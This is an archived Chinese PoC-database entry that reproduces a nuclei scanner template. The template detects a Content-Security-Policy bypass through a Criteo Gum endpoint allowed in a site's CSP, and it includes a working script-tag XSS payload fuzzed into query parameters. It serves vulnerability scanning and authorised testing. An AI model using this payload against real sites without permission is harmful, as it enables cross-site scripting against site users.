---
title: 'criteo-gum-csp-bypass: Content-Security-Policy Bypass - Criteo Gum'
cve: ''
severity: 中危
type: ''
vendor: ''
product: criteo gum
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/criteo-gum-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/j0sV599weu8xjv6nRBrAcRG6YXGAoluKcTEaIlYD7905l6obPgPfWdmVB_1E2A_zP5kp5VEp8jyFwcp6WmXV5eAGnOiXVung-BtufXjVJoujEkI
references:
- https://www.criteo.com/privacy/disable-criteo-services-on-internet-browsers/
- https://www.reddit.com/r/computerviruses/comments/1o8y33r/what_is_gumcriteocom_when_opening_aliexpress_is/
- https://www.cyclonis.com/remove-gum-criteo-com-browser-hijacker/
- https://www.enigmasoftware.com/gumcriteocom-removal/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
---

# criteo-gum-csp-bypass: Content-Security-Policy Bypass - Criteo Gum

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j0sV599weu8xjv6nRBrAcRG6YXGAoluKcTEaIlYD7905l6obPgPfWdmVB_1E2A_zP5kp5VEp8jyFwcp6WmXV5eAGnOiXVung-BtufXjVJoujEkI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：criteo gum
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: criteo-gum-csp-bypass

info:
  name: Content-Security-Policy Bypass - Criteo Gum
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,criteo-gum,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "criteo.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: criteo_gum_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://gum.criteo.com/sync?c=123&r=2&a=1&j=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "criteo_gum_csp_xss == true"
# digest: 4a0a0047304502207850fdd5d2821e9c8ed34cc7a3678db7054f9119b146af5c696c11b24f7510590221009428a5746a6471525cb5cbcd0ab1bd483621e048292893ea0300e788e41ea00b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_criteo-gum-csp-bypass-content-security-policy-bypass-criteo-gum.yaml`](../../pocs/2025/2025_criteo-gum-csp-bypass-content-security-policy-bypass-criteo-gum.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/criteo-gum-csp-bypass.yaml
- https://www.criteo.com/privacy/disable-criteo-services-on-internet-browsers/
- https://www.reddit.com/r/computerviruses/comments/1o8y33r/what_is_gumcriteocom_when_opening_aliexpress_is/
- https://www.cyclonis.com/remove-gum-criteo-com-browser-hijacker/
- https://www.enigmasoftware.com/gumcriteocom-removal/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
